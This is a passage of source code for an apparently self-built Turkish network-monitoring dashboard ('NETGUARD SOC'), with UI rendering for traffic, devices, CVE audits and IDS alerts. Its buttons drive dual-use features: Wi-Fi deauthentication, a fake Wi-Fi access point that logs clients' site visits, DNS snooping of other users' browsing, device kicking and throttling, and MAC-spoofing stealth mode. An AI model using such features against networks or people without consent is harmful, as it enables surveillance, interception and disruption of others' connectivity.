    bDeauth.title = "Monitor Mode adaptör varsa havadan Wi-Fi bağlantısını koparır";
    bDeauth.disabled = !appData.has_scapy;
    bDeauth.onclick = () => sendDeauth(d.mac);

    actBox.append(bW, bB, bDeauth);
  }

  const bdDetails = d.blocked_domains_detail || [];
  $("blockedDomainsList").innerHTML = bdDetails.length
    ? bdDetails.map(bd => {
        const isHit = (bd.hit_count || 0) > 0;
        const isErr = (bd.status_label || "").startsWith("Engellenemiyor");
        const tagCls = isHit ? "tag-blk" : (isErr ? "tag-rogue" : "tag-watch");
        const stTxt = isHit ? `✓ Engellendi (${bd.hit_count} istek)` : (bd.status_label || "Bekleniyor");
        return `<span class="tag ${tagCls}" style="cursor:pointer" title="${escHtml(bd.reason || '')}" onclick="toggleDomainBlock('${d.ip}','${escHtml(bd.domain)}','remove')">🚫 ${escHtml(bd.domain)} · ${escHtml(stTxt)} ✕</span>`;
      }).join("")
    : '<span style="color:var(--dim);font-size:11px">Bu cihaz için engellenmiş site yok.</span>';

  $("fcTimeline").innerHTML = (d.timeline && d.timeline.length)
    ? d.timeline.map(st => `
        <div class="step-item ${st.type}">
          <span class="feed-time">${st.time}</span>
          <div style="flex:1">
            <div style="font-weight:600;color:var(--text)">${st.title} ${st.count > 1 ? `<span class="port-badge">x${st.count}</span>` : ""}</div>
            <div style="font-size:11px;color:var(--muted);margin-top:2px">${st.detail}</div>
          </div>
        </div>`).join("")
    : '<div style="color:var(--dim);font-size:12px;padding:12px">Henüz adım kaydedilmedi. Cihazın adımlarını görmek için <b>"Gerçek Trafiği İzle"</b> butonuna basın.</div>';

  const sf = $("fcSiteFilter").value.trim().toLowerCase();
  const sitesFiltered = (d.recent_sites || []).filter(s => !s.is_noise && (!sf || s.site.includes(sf) || s.brand.toLowerCase().includes(sf)));
  $("fcSites").innerHTML = sitesFiltered.length
    ? sitesFiltered.map(s => `
        <div class="site-card">
          <div class="site-left">
            <span class="feed-time">${s.time}</span>
            <span class="site-brand">${s.brand}</span>
            <span class="site-root">${s.site}</span>
          </div>
          <button class="btn btn-block" style="padding:4px 8px;font-size:10.5px" onclick="toggleDomainBlock('${d.ip}','${s.site}','add')">Engelle</button>
        </div>`).join("")
    : '<div style="color:var(--dim);font-size:12px;padding:12px">Site ziyareti bekleniyor...</div>';

    const vList = d.vulns || [];
  $("fcVulns").innerHTML = vList.length
    ? vList.map(v => {
        const isPatched = v.status === "Yamalandı";
        const sevCls = v.severity === "Kritik" ? "tag-blk" : v.severity === "Yüksek" ? "tag-rogue" : "tag-watch";
        return `<div class="site-card">
          <div class="site-left">
            <span class="tag ${isPatched ? 'tag-on' : sevCls}">${escHtml(v.severity)}</span>
            <span class="port-badge">${escHtml(v.cve)}</span>
            ${v.port ? `<span class="mono" style="color:var(--muted)">${escHtml(v.port)} ${escHtml(v.service)}</span>` : ""}
            <span style="color:${isPatched ? 'var(--dim);text-decoration:line-through' : 'var(--text)'}">${escHtml(v.note || v.version || "-")}</span>
          </div>
          <div class="btn-group">
            <button class="btn ${isPatched ? 'btn-ghost' : 'btn-norm'}" style="padding:4px 8px;font-size:11px" onclick="setVulnStatus('${v.id}','${isPatched ? 'Açık' : 'Yamalandı'}')">${isPatched ? 'Tekrar Aç' : '✓ Yamalandı'}</button>
            <button class="btn btn-block" style="padding:4px 8px;font-size:11px" onclick="deleteVuln('${v.id}')">Sil</button>
          </div>
        </div>`;
      }).join("")
    : '<div style="color:var(--dim);font-size:12px;padding:12px">Bu cihaz için kayıtlı zafiyet veya yama notu yok. Derin tarama sonuçlarından "+ CVE Kaydet" ile ekleyebilirsiniz.</div>';

  $("fcRemotes").innerHTML = (d.remote_ips && d.remote_ips.length)
    ? d.remote_ips.map(r => `
        <div class="feed-item">
          <span class="feed-time">${r.time}</span>
          <span class="feed-ip">${r.ip}</span>
          <span class="feed-proto">${r.proto}</span>
        </div>`).join("")
    : '<div style="color:var(--dim);font-size:12px;padding:12px">Harici IP bağlantısı bekleniyor...</div>';

  const fHist = d.history || [];
  drawChart("focusChart", [
    {data: fHist.map(x => x.d), color: "#34d399"},
    {data: fHist.map(x => x.u), color: "#38bdf8"}
  ], 90, "90 sn önce");
}


function renderRoguePanel() {
  if (!appData) return;
  const fw = appData.fake_wifi || {};
  const rClients = fw.clients_detail || [];

  if ($("rogueClientCount")) $("rogueClientCount").textContent = fw.client_count ?? rClients.length;
  if ($("rogueActiveCountSub")) $("rogueActiveCountSub").textContent = `${fw.active_client_count ?? 0} aktif istemci`;
  if ($("rogueDownKbps")) $("rogueDownKbps").textContent = `${(fw.total_down_kbps ?? 0).toFixed(1)} Kbps`;
  if ($("rogueUpKbps")) $("rogueUpKbps").textContent = `${(fw.total_up_kbps ?? 0).toFixed(1)} Kbps`;
  if ($("rogueTotalBytes")) $("rogueTotalBytes").textContent = fmtB(fw.total_bytes ?? 0);
  if ($("rogueSubnetSub")) {
    const vIp = fw.virtual_ip || "192.168.137.1";
    $("rogueSubnetSub").textContent = fw.active ? `Sanal GW: ${vIp}` : "Yayın kapalı · 192.168.137.0/24";
  }

  const tb = $("rogueClientsBody");
  if (tb) {
    if (!rClients.length) {
      tb.innerHTML = '<tr><td colspan="7"><div class="empty-state"><div class="es-icon">📶</div>Sahte Wi-Fi ağına henüz bağlanan cihaz yok.</div></td></tr>';
    } else {
      tb.innerHTML = rClients.map(d => {
        const stBadge = d.control_mode === "block"
          ? '<span class="tag tag-blk">Ağdan Atıldı</span>'
          : d.control_mode === "throttle"
            ? '<span class="tag tag-rogue">Hız Kısıtlı</span>'
            : d.control_mode === "watch"
              ? '<span class="tag tag-watch">İzlemede</span>'
              : d.active
                ? '<span class="tag tag-on">Aktif</span>'
                : '<span class="tag tag-off">Pasif</span>';
        return `<tr>
          <td class="mono"><b>${escHtml(d.ip)}</b></td>
          <td><div style="font-weight:600">${escHtml(d.display_name)}</div><div style="font-size:11px;color:var(--muted)">${escHtml(d.device_type)}</div></td>
          <td><div class="mono">${escHtml(d.mac)}</div><div style="font-size:11px;color:var(--cyan)">${escHtml(d.vendor)}</div></td>
          <td class="mono"><span class="c-green">↓${d.down_kbps}</span> / <span class="c-cyan">↑${d.up_kbps}</span> <span style="font-size:10px;color:var(--dim)">Kbps</span></td>
          <td class="mono">${fmtB((d.rx_bytes || 0) + (d.tx_bytes || 0))}</td>
          <td><span style="color:var(--green);font-weight:500">${escHtml(d.current_app || "-")}</span></td>
          <td>
            <div class="btn-group">
              ${stBadge}
              <button class="btn btn-watch" style="padding:4px 8px;font-size:11px" onclick="openDeviceFocus('${escHtml(d.ip)}','${escHtml(d.mac)}',true)">İzle/Odak</button>
              <button class="btn btn-amber" style="padding:4px 8px;font-size:11px" onclick="setDeviceMode('${escHtml(d.ip)}','${escHtml(d.mac)}','${d.control_mode === 'throttle' ? 'normal' : 'throttle'}')">${d.control_mode === 'throttle' ? 'Normal' : 'Yavaşlat'}</button>
              <button class="btn btn-block" style="padding:4px 8px;font-size:11px" onclick="setDeviceMode('${escHtml(d.ip)}','${escHtml(d.mac)}','${d.control_mode === 'block' ? 'normal' : 'block'}')">${d.control_mode === 'block' ? 'Geri Al' : 'At'}</button>
            </div>
          </td>
        </tr>`;
      }).join("");
    }
  }

  const sitesBox = $("rogueSitesFeed");
  if (sitesBox) {
    const rSites = fw.recent_sites || [];
    sitesBox.innerHTML = rSites.length
      ? rSites.map(s => `<div class="site-card">
          <div class="site-left">
            <span class="feed-time">${escHtml(s.time)}</span>
            <span class="site-dev">${escHtml(s.device_name)} (${escHtml(s.ip)})</span>
            <span class="site-brand">${escHtml(s.brand)}</span>
            <span class="site-root">${escHtml(s.site)}</span>
          </div>
          <span class="feed-proto ${s.proto === 'ENGELLENDİ' ? 'blk' : ''}">${escHtml(s.proto)}</span>
        </div>`).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:12px">Sahte Wi-Fi cihazlarından henüz site ziyareti yakalanmadı.</div>';
  }

  const evBox = $("rogueEventsFeed");
  if (evBox) {
    const rEv = fw.events || [];
    evBox.innerHTML = rEv.length
      ? rEv.map(e => `<div class="feed-item">
          <span class="feed-time">${escHtml(e.time)}</span>
          <span>${escHtml(e.msg)}</span>
        </div>`).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:12px">Henüz sahte Wi-Fi olayı yok.</div>';
  }
}

function renderFeeds() {
  if (!appData) return;
  const showNoise = $("showNoiseToggle").checked;
  const cleanLogs = appData.dns_logs.filter(x => showNoise || !x.is_noise);

  if (!dnsPaused) {
    const qDns = $("dnsSearch").value.trim().toLowerCase();
    const dnsFiltered = cleanLogs.filter(x =>
      !qDns || x.ip.includes(qDns) || x.site.includes(qDns) ||
      x.brand.toLowerCase().includes(qDns) || (x.device_name || "").toLowerCase().includes(qDns)
    );

    $("fullDnsFeed").innerHTML = dnsFiltered.length
      ? dnsFiltered.map(x => `
          <div class="site-card">
            <div class="site-left">
              <span class="feed-time">${x.time}</span>
              <span class="site-dev">📱 ${x.device_name} (${x.ip})</span>
              <span class="site-brand">${x.brand}</span>
              <span class="site-root">${x.site}</span>
              <span class="site-raw">${x.raw_domain !== x.site ? "(" + x.raw_domain + ")" : ""}</span>
            </div>
            <span class="feed-proto ${x.proto === 'ENGELLENDİ' ? 'blk' : ''}">${x.proto}</span>
          </div>`).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:12px">Henüz kullanıcı site ziyareti yakalanmadı.</div>';
  }

  $("miniDnsFeed").innerHTML = cleanLogs.slice(0, 10).map(x => `
    <div class="site-card" style="padding:8px 11px">
      <div class="site-left" style="gap:8px">
        <span class="feed-time">${x.time}</span>
        <span class="site-dev" style="font-size:11px">${x.device_name}</span>
        <span class="site-brand" style="font-size:12.5px">${x.brand}</span>
        <span class="site-root">${x.site}</span>
      </div>
    </div>`).join("") || '<div style="color:var(--dim);font-size:12px">Site ziyareti bekleniyor...</div>';

  const evHtml = appData.events.length
    ? appData.events.map(e => {
        const col = e.kind === "uyarı" ? "var(--amber)" : e.kind === "yeni" ? "var(--cyan)" : "var(--muted)";
        return `<div class="feed-item">
          <span class="feed-time">${e.time}</span>
          <span style="color:${col};font-weight:700;font-size:10px;text-transform:uppercase;min-width:48px">${e.kind}</span>
          <span>${e.msg}</span>
        </div>`;
      }).join("")
    : '<div style="color:var(--dim);font-size:12px;padding:12px">Henüz olay kaydı yok.</div>';

  $("fullEventFeed").innerHTML = evHtml;
  $("miniEventFeed").innerHTML = appData.events.slice(0, 12).map(e => `
    <div class="feed-item">
      <span class="feed-time">${e.time}</span>
      <span>${e.msg}</span>
    </div>`).join("") || '<div style="color:var(--dim);font-size:12px">Olay bekleniyor...</div>';
}


let auditData = null;

async function fetchSessionAudit() {
  try {
    const r = await fetch("/api/session_audit", {cache: "no-store"});
    if (!r.ok) return;
    auditData = await r.json();
    renderAuditTab();
  } catch (e) {}
}

async function startAuditScanAll() {
  const btn = $("btnAuditScanAll");
  if (btn) btn.disabled = true;
  try {
    const r = await fetch("/api/session_audit/scan", {method: "POST"});
    const res = await r.json();
    showToast(res.msg || "Tarama başlatıldı", res.ok ? "ok" : "err");
    await fetchSessionAudit();
  } catch (e) {
    showToast("Tarama başlatılamadı: " + e.message, "err");
  } finally {
    if (btn && (!auditData || !auditData.running)) btn.disabled = false;
  }
}

async function stopAuditScanAll() {
  const stopBtn = $("btnAuditStopAll");
  if (stopBtn) stopBtn.disabled = true;
  try {
    const r = await fetch("/api/session_audit/stop", {method: "POST"});
    const res = await r.json();
    showToast(res.msg || "Tarama durduruluyor", res.ok ? "ok" : "err");
    await fetchSessionAudit();
  } catch (e) {
    showToast("Tarama durdurulamadı: " + e.message, "err");
  } finally {
    if (stopBtn) stopBtn.disabled = false;
  }
}

let currentAuditFilter = "all";

function setAuditFilter(mode, el) {
  currentAuditFilter = mode;
  document.querySelectorAll("#tab-audit .filter-btn[data-afilter]").forEach(b => b.classList.remove("active"));
  if (el) el.classList.add("active");
  renderAuditTab();
}

function copyTextValue(val) {
  if (!val) return;
  if (navigator.clipboard && navigator.clipboard.writeText) {
    navigator.clipboard.writeText(val).then(() => showToast("Kopyalandı: " + val, "ok")).catch(() => {});
  }
}

function renderAuditTab() {
  if (!auditData) return;
  const allRows = auditData.rows || [];
  if ($("navAuditCount")) $("navAuditCount").textContent = allRows.length;

  const q = ($("auditSearch") ? $("auditSearch").value : "").trim().toLowerCase();
  const rows = allRows.filter(r => {
    const isOnline = (r.connection_status || "").includes("Aktif");
    const isRogue = (r.network_zone || "").includes("Sahte Wi-Fi");
    if (currentAuditFilter === "online" && !isOnline) return false;
    if (currentAuditFilter === "left" && isOnline) return false;
    if (currentAuditFilter === "rogue" && !isRogue) return false;
    if (currentAuditFilter === "cve" && !(Number(r.open_cves || 0) > 0)) return false;
    if (!q) return true;
    return [
      r.ip, r.mac, r.display_name, r.device_type, r.vendor,
      r.hostname, r.ports, r.versions, r.recent_sites, r.remote_ips, r.blocked_domains
    ].join(" ").toLowerCase().includes(q);
  });

  const running = Boolean(auditData.running);
  const prog = auditData.progress || 0;
  const tot = auditData.total || allRows.length;
  const curIp = auditData.current_ip || "";

  const btn = $("btnAuditScanAll");
  const stopBtn = $("btnAuditStopAll");
  if (btn) {
    btn.disabled = running;
    btn.innerHTML = running
      ? `⏳ Taranıyor (${prog}/${tot})...`
      : `${UI_ICONS.search} Tara`;
  }
  if (stopBtn) {
    stopBtn.style.display = running ? "inline-flex" : "none";
    stopBtn.disabled = !running;
  }

  if ($("auditStatusText")) {
    $("auditStatusText").textContent = running
      ? `Cihazlar tek tek taranıyor · Şu an taranan IP: ${curIp || "..."}`
      : (auditData.last_completed
          ? `Son tam tarama tamamlandı (${auditData.last_completed}) · Gösterilen: ${rows.length} / ${allRows.length} cihaz`
          : `Gösterilen: ${rows.length} / ${allRows.length} cihaz (ağa girip çıkan tüm kayıtlar dahil)`);
  }
  if ($("auditProgressText")) {
    $("auditProgressText").textContent = `${prog} / ${tot}`;
  }

  const tb = $("auditTableBody");
  if (!tb) return;
  if (!rows.length) {
    tb.innerHTML = '<tr><td colspan="7"><div class="empty-state"><div class="es-icon">📋</div>Filtreye uygun cihaz kaydı bulunamadı.</div></td></tr>';
    return;
  }

  tb.innerHTML = rows.map(r => {
    const isOnline = (r.connection_status || "").includes("Aktif");
    const stTag = isOnline
      ? '<span class="tag tag-on">Ağda</span>'
      : '<span class="tag tag-off">Çıktı / Pasif</span>';
    return `<tr>
      <td class="mono">
        <b>${escHtml(r.ip)}</b>
        <span class="edit-icon" title="IP adresini kopyala" onclick="copyTextValue('${escHtml(r.ip)}')">📋</span>
        <div style="font-size:10.5px;color:var(--muted)">${escHtml(r.mac)} <span class="edit-icon" title="MAC adresini kopyala" onclick="copyTextValue('${escHtml(r.mac)}')">📋</span></div>
        <div style="font-size:10.5px;color:var(--amber)">${escHtml(r.network_zone)}</div>
      </td>
      <td>
        <div style="font-weight:600">${escHtml(r.display_name)}</div>
        <div style="font-size:11px;color:var(--cyan)">${escHtml(r.device_type)} · ${escHtml(r.vendor)}</div>
        <div style="font-size:10.5px;color:var(--muted)">Host: <span class="mono">${escHtml(r.hostname)}</span> · Seri: <span class="mono c-cyan">${escHtml(r.serial_number || "-")}</span> · Anakart: <span class="mono c-amber">${escHtml(r.motherboard || "-")}</span> · Ping: <span class="mono">${escHtml(r.ping_ms)} ms</span></div>
      </td>
      <td>
        ${stTag}
        <div style="font-size:10.5px;color:var(--muted);margin-top:4px">${escHtml(r.status_history || "-")}</div>
      </td>
      <td>
        <div class="mono" style="font-size:11px;color:var(--cyan)">Portlar: ${escHtml(r.ports)}</div>
        <div style="font-size:11px;color:var(--green);margin-top:3px">Sürümler: ${escHtml(r.versions)}</div>
      </td>
      <td>
        <div style="font-size:11px;font-weight:600;color:var(--indigo)">Mod: ${escHtml(r.control_mode)}</div>
        <div class="mono" style="font-size:11px;margin-top:2px"><span class="c-green">↓${r.down_kbps}</span> / <span class="c-cyan">↑${r.up_kbps}</span> Kbps · ${fmtB(r.total_bytes || 0)}</div>
        <div style="font-size:10.5px;color:var(--muted);margin-top:2px">Son: ${escHtml(r.current_site || "-")}</div>
      </td>
      <td style="font-size:11px;max-width:260px">
        <div><b style="color:var(--muted)">Siteler:</b> ${escHtml(r.recent_sites)}</div>
        <div style="margin-top:2px"><b style="color:var(--muted)">Harici IP:</b> <span class="mono">${escHtml(r.remote_ips)}</span></div>
        <div style="margin-top:2px"><b style="color:var(--red)">Engelli:</b> ${escHtml(r.blocked_domains)}</div>
      </td>
      <td style="font-size:11px">
        <div>İlk: <span class="mono">${escHtml(r.first_seen)}</span></div>
        <div>Son: <span class="mono">${escHtml(r.last_seen)}</span></div>
        <div>Tarama: <span class="mono c-cyan">${escHtml(r.audit_scanned_at)}</span></div>
        <div style="margin-top:3px">Açık CVE: <b class="${r.open_cves > 0 ? 'c-red' : 'c-green'}">${r.open_cves}</b></div>
      </td>
    </tr>`;
  }).join("");
}


async function toggleStealthMode() {
  const cur = Boolean(appData && appData.stealth && appData.stealth.enabled);
  const nextEnable = !cur;
  const spoofMac = Boolean($("stealthMacCheck") && $("stealthMacCheck").checked);
  const ipRotate = Boolean($("stealthIpRotCheck") && $("stealthIpRotCheck").checked);
  try {
    const r = await fetch("/api/stealth", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({enable: nextEnable, spoof_mac: spoofMac, ip_rotate: ipRotate, ip_rotate_interval: 45})
    });
    const res = await r.json();
    showToast(res.msg || (nextEnable ? "Gizlenme aktif" : "Gizlenme kapatıldı"), res.ok ? "ok" : "err");
    update();
  } catch (e) {
    showToast("Gizlenme işlemi hatası: " + e.message, "err");
  }
}

async function update() {
  try {
    const ctrl = new AbortController();
    const tid = setTimeout(() => ctrl.abort(), 3000);
    const r = await fetch("/api/data", {cache: "no-store", signal: ctrl.signal});
    clearTimeout(tid);
    if (!r.ok) throw Error("HTTP " + r.status);
    appData = await r.json();
    failCount = 0;

    $("statusDot").className = "dot";
    $("statusText").textContent = "CANLI İZLEME AKTİF";
    const stInfo = appData.stealth || {};
    const bSt = $("btnStealthToggle");
    if (bSt) {
      const isStealth = Boolean(stInfo.enabled);
      bSt.className = "btn " + (isStealth ? "btn-norm active" : "btn-ghost");
      bSt.textContent = isStealth ? "🛡 Gizli Mod Aktif (Kapat)" : "🕶 Ağda Gizlen";
      bSt.title = stInfo.last_msg || "Ağda ping ve keşiflere karşı gizlen";
    }
    const upTxt = appData.uptime_str || "00:00:00";
    if ($("sbUptime")) $("sbUptime").textContent = upTxt;
    _setScanBtnBusy(Boolean(appData.scanning));
    $("metaLine").textContent = `Çalışma süresi: ${upTxt} · Son güncelleme: ${appData.time} · Hedef: ${appData.target} · ${appData.scanning ? "Ağ taranıyor..." : "Son tarama: " + (appData.last_scan || "-")}`;

    $("sbIface").textContent = appData.iface;
    $("sbNet").textContent = appData.network;
    $("sbGw").textContent = appData.gateway || "-";
    $("sbOwn").textContent = appData.own_ip;
    $("sbScapy").textContent = appData.has_scapy ? "Aktif (Npcap)" : "Eksik";
    $("sbScapy").className = "sys-val " + (appData.has_scapy ? "ok" : "warn");
    const vpnInf = appData.vpn || {};
    if ($("sbVpn")) {
      $("sbVpn").textContent = vpnInf.active ? (vpnInf.primary_iface || "Aktif") : "Kapalı";
      $("sbVpn").className = "sys-val " + (vpnInf.active ? "ok" : "");
    }

    const activeDevs = appData.devices.filter(x => x.active).length;
    const cleanSiteCount = appData.dns_logs.filter(x => !x.is_noise).length;
    $("navDevCount").textContent = activeDevs;
    $("navDnsCount").textContent = cleanSiteCount;
    $("navEvCount").textContent = appData.events.length;

    const watchedCount = appData.devices.filter(x => x.control_mode === "watch").length;
    $("navFocusBadge").textContent = watchedCount ? `${watchedCount} CANLI` : "ODAK";
    $("navFocusBadge").className = "nav-badge" + (watchedCount ? " live" : "");

    // Fake Wi-Fi status
    const fw = appData.fake_wifi || {};
    $("navWifiBadge").textContent = fw.active ? "AKTİF" : "KAPALI";
    $("navWifiBadge").className = "nav-badge " + (fw.active ? "live" : "off");
    $("apStatusBadge").className = "tag " + (fw.active ? "tag-on" : "tag-off");
    const apTxt = fw.active ? `YAYINDA: ${fw.ssid} (${fw.virtual_ip || '192.168.137.1'})` : "YAYIN KAPALI";
    $("apStatusBadge").textContent = apTxt;
    if ($("apGwIpText")) $("apGwIpText").textContent = fw.virtual_ip || "192.168.137.1";
    if ($("apVifaceText")) $("apVifaceText").textContent = fw.virtual_iface || (fw.active ? "192.168.137.0/24" : "Pasif");
    if ($("apConfigBadge")) {
      $("apConfigBadge").className = "tag " + (fw.active ? "tag-on" : "tag-off");
      $("apConfigBadge").textContent = apTxt;
    }
    if ($("apGwIpText")) {
      $("apGwIpText").textContent = fw.virtual_ip || "192.168.137.1";
    }

    const t = appData.traffic;
    $("kpiDown").textContent = t.down.toFixed(2) + " Mbps";
    $("kpiDownSub").textContent = "Zirve: " + t.peak_down.toFixed(2) + " Mbps";
    $("kpiUp").textContent = t.up.toFixed(2) + " Mbps";
    $("kpiUpSub").textContent = "Zirve: " + t.peak_up.toFixed(2) + " Mbps";

    const gw = appData.ping.gateway;
    $("kpiGw").textContent = gw.last != null ? gw.last.toFixed(0) + " ms" : "-- ms";
    $("kpiGw").className = "kpi-val " + msCls(gw.last);
    $("kpiGwSub").textContent = gw.avg != null ? `Ort ${gw.avg.toFixed(0)} ms · Kayıp %${gw.loss.toFixed(0)}` : "Ölçülüyor...";

    const net = appData.ping.internet;
    $("kpiInet").textContent = net.last != null ? net.last.toFixed(0) + " ms" : "-- ms";
    $("kpiInet").className = "kpi-val " + msCls(net.last);
    $("kpiInetSub").textContent = net.avg != null ? `Ort ${net.avg.toFixed(0)} ms · Kayıp %${net.loss.toFixed(0)}` : "Ölçülüyor...";

    $("kpiDevs").textContent = activeDevs;
    $("kpiDevsSub").textContent = "Toplam kayıtlı cihaz: " + appData.devices.length;
    $("kpiTot").textContent = "↓ " + fmtB(t.total_down);
    $("kpiTotSub").textContent = `↑ ${fmtB(t.total_up)} · Açık bağlantı: ${t.connections ?? 0}`;

    syncTermTargets();
    renderDeviceTypeSummary();
    renderOverviewWidgets();
    renderOutageAndAutomation();
    renderSpeedtestBadge();
    renderTorBadge();
    renderIncomingPings();
    renderIdsAlerts();
    renderNetworkDensity();
    renderDevices();
    renderRoguePanel();
    renderFocusPanel();
    renderFeeds();

    if ($("tab-overview").classList.contains("active")) {
      const hs = appData.history;
      drawChart("trafficChart", [{data: hs.map(x => x.d), color: "#34d399"}, {data: hs.map(x => x.u), color: "#38bdf8"}], 300, "5 dk önce");
      drawChart("pingChart", [{data: hs.map(x => x.gw), color: "#38bdf8"}, {data: hs.map(x => x.net), color: "#fbbf24"}], 300, "5 dk önce");
    }
    if ($("tab-topology").classList.contains("active")) drawTopology();
    if ($("tab-audit").classList.contains("active") || (auditData && auditData.running)) {
      fetchSessionAudit();
    }
  } catch (e) {
    failCount++;
    if (failCount >= 3) {
      $("statusDot").className = "dot off";
      $("statusText").textContent = "YENİDEN BAĞLANIYOR...";
    }
  }
}

$("devSearch").addEventListener("input", renderDevices);
if ($("termInput")) {
  $("termInput").addEventListener("keydown", (e) => {
    if (!termCmdHistory.length) return;
    if (e.key === "ArrowUp") {
      e.preventDefault();
      termHistIdx = Math.max(0, termHistIdx - 1);
      $("termInput").value = termCmdHistory[termHistIdx] || "";
    } else if (e.key === "ArrowDown") {
      e.preventDefault();
      termHistIdx = Math.min(termCmdHistory.length, termHistIdx + 1);
      $("termInput").value = termCmdHistory[termHistIdx] || "";
    }
  });
}
if ($("auditSearch")) $("auditSearch").addEventListener("input", renderAuditTab);
$("dnsSearch").addEventListener("input", renderFeeds);
$("fcSiteFilter").addEventListener("input", renderFocusPanel);
window.addEventListener("resize", () => {
  if (appData) {
    const hs = appData.history;
    drawChart("trafficChart", [{data: hs.map(x => x.d), color: "#34d399"}, {data: hs.map(x => x.u), color: "#38bdf8"}], 300, "5 dk önce");
    drawChart("pingChart", [{data: hs.map(x => x.gw), color: "#38bdf8"}, {data: hs.map(x => x.net), color: "#fbbf24"}], 300, "5 dk önce");
    renderFocusPanel();
    if ($("tab-topology").classList.contains("active")) drawTopology();
  }
});

update();
setInterval(update, 2000);
</script>
<script>
// External IDS alerts are shown inside the existing overview, not as a separate lab screen.
(function () {
  const target = document.getElementById('miniEventFeed');
  if (!target || !target.parentElement) return;
  const pane = document.createElement('div');
  pane.className = 'panel';
  pane.style.marginTop = '16px';
  pane.innerHTML = '<div class="panel-head"><h2 class="panel-title">Harici IDS · Suricata</h2><span class="panel-hint" id="dxExternalIdsState">Yükleniyor</span></div><div class="feed" id="dxExternalIdsFeed" style="max-height:240px"></div>';
  const overview = target.closest('.section') || target.parentElement.parentElement;
  overview.appendChild(pane);
  async function updateExternalIds() {
    const state = document.getElementById('dxExternalIdsState');
    const feed = document.getElementById('dxExternalIdsFeed');
    try {
      const response = await fetch('/api/ids_external', {cache: 'no-store'});
      if (!response.ok) throw new Error('API unavailable');
      const result = await response.json();
      state.textContent = !result.configured ? 'Yapılandırılmadı' : (result.ok ? 'Aktif · ' + result.alerts.length + ' alarm' : 'Log okunamadı');
      const safe = (value) => String(value == null ? '' : value).replace(/[&<>"']/g, (ch) => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[ch]));
      feed.innerHTML = (result.alerts || []).slice(0, 20).map(x =>
        '<div class="feed-item"><span class="feed-time">' + safe(x.timestamp) + '</span><span class="feed-ip">' + safe(x.src_ip) + '</span><span class="site-dev">' + safe(x.signature) + '</span></div>'
      ).join('') || '<div class="empty-state">Harici IDS alarmı yok veya Suricata EVE dosyası yapılandırılmamış.</div>';
    } catch (e) {
      state.textContent = 'Bağlantı hatası';
      feed.textContent = 'Harici IDS verileri alınamadı.';
    }
  }
  updateExternalIds();
  setInterval(updateExternalIds, 8000);
})();
</script>
</body>
</html>
"""


# ---------------------------------------------------------------- terminal çıktısı
def spark(vals, width=40):
    vals = list(vals)[-width:]
    mx = max((v for v in vals if v is not None), default=0) or 1
    return "".join(" " if v is None else BARS[min(7, int(v / mx * 7))]
                   for v in vals)


def fmt_bytes(n):
    for unit in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024:
            return f"{n:.1f} {unit}"
        n /= 1024
    return f"{n:.1f} PB"


def ms_col(v):
    if v is None:
        return RED
    return G if v < 50 else Y if v < 150 else RED


def ping_line(label, ip, stats):
    last, avg, mn, mx, loss = stats.summary()
    if not stats.h:
        return f"  {label:<9} {ip:<15} ölçülüyor..."
    now = "yanıt yok" if last is None else f"{last:.0f} ms"
    detail = "" if avg is None else (
        f"ort {avg:.0f} | min {mn:.0f} | maks {mx:.0f} | ")
    lc = G if loss == 0 else Y if loss < 10 else RED
    return (f"  {label:<9} {ip:<15} {ms_col(last)}{now:<10}{R} "
            f"{GR}{detail}{R}kayıp {lc}%{loss:.0f}{R}  "
            f"{C}{spark(stats.h)}{R}")


def devices_table(devices, insp):
    cols = [("IP", 15), ("MAC", 17), ("ÜRETİCİ", 18), ("CİHAZ / ETİKET", 22),
            ("TRAFİK (Kbps)", 15), ("PING", 7), ("DURUM", 10)]
    lines = ["  " + B + " ".join(n.ljust(w) for n, w in cols) + R]
    if not devices:
        lines.append(f"  {GR}Cihaz bulunamadı / tarama bekleniyor...{R}")
    for d in devices[:30]:
        ip = d["ip"]
        st_b = insp.dev_stats.get(ip) if insp else None
        rate_s = f"↓{st_b['down_kbps']}/↑{st_b['up_kbps']}" if st_b else "-"
        lat = f"{d['ping_ms']}ms" if d.get("ping_ms") is not None else "-"
        label = d.get("alias") or d["device_type"]
        vals = [ip, d["mac"], d["vendor"], label, rate_s, lat]
        row = " ".join(str(v)[:w].ljust(w) for v, (_, w) in zip(vals, cols))
        mode = insp.modes.get(ip, {}).get("mode") if insp else None
        if mode == "block":
            st = RED + "Atıldı".ljust(10)
        elif mode == "throttle":
            st = Y + "Kısıtlı".ljust(10)
        elif mode == "watch":
            st = C + "Odak İzle".ljust(10)
        else:
            st = (G + "Aktif".ljust(10) if d["active"] else GR + "Pasif".ljust(10))
        lines.append("  " + row + " " + st + R)
    return lines


def render(traffic, gw_stats, net_stats, sc, insp, args, web_url):
    L = [f"{B}{C}NETGUARD SOC v5.0{R}  {GR}{datetime.now():%H:%M:%S} | süre: {format_uptime()} | "
         f"arayüz: {traffic.iface} | ağ: {sc.net} | bu PC: {sc.own_ip}{R}", ""]
    L.append(f"{B}TRAFİK{R}")
    L.append(f"  {G}↓ {traffic.cur_d:8.3f} Mbps{R} (zirve {traffic.peak_d:.2f}) "
             f"{G}{spark(traffic.down)}{R}")
    L.append(f"  {C}↑ {traffic.cur_u:8.3f} Mbps{R} (zirve {traffic.peak_u:.2f}) "
             f"{C}{spark(traffic.up)}{R}")
    n = conn_count()
    L.append(f"  {GR}Oturum toplamı: ↓ {fmt_bytes(traffic.tot_d)}  "
             f"↑ {fmt_bytes(traffic.tot_u)}"
             f"{'' if n is None else f'  | açık bağlantı: {n}'}{R}")
    L += ["", f"{B}PING{R}",
          ping_line("Modem", sc.gateway or "-", gw_stats),
          ping_line("İnternet", args.target, net_stats), ""]
    active = sum(1 for d in sc.devices if d["active"])
    state = f"{Y}taranıyor...{R}" if sc.scanning else (
        f"{GR}son tarama {sc.last_scan:%H:%M:%S}{R}" if sc.last_scan
        else f"{GR}bekleniyor{R}")
    L.append(f"{B}CİHAZLAR{R}  {len(sc.devices)} kayıt, {G}{active} aktif{R}  ({state})")
    L += devices_table(sc.devices, insp)
    web_info = f" | Web Kontrol Merkezi: {C}{web_url}{GR}" if web_url else ""
    L += ["", f"{GR}Çıkış: Ctrl+C{web_info}{R}"]
